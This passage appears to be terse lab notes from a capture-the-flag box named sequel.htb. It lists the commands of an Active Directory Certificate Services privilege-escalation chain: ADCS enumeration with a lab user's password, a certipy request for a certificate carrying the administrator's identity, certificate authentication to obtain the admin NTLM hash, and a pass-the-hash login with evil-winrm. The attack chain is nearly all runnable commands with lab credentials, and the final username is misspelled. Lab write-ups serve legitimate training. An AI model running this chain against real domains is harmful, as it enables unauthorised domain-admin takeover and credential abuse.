
```
crackmapexec ldap 10.10.11.202 -u ryan.cooper -p NuclearMosquito3 -M adcs
```


### Certipy-ad
```
certipy-ad find -u ryan.cooper -p NuclearMosquito3 -target sequel.htb -text -stdout -vulnerable
```

```
certipy req -u ryan.cooper -p NuclearMosquito3 -target sequel.htb -upn administrator@sequel.htb -ca sequel-dc-ca -template UserAuthentication
```

```
sudo ntpdate -u sequel.htb
```


```
certipy auth -pfx administrator.pfx
```

```
evil-winrm -i 10.129.9.129 -u adiministrator -H a52f78e4c751e5f5e17e1e9f3e58f4ee
```

### Certify

```
.\Certify.exe find /vulnerable /currentuser
```

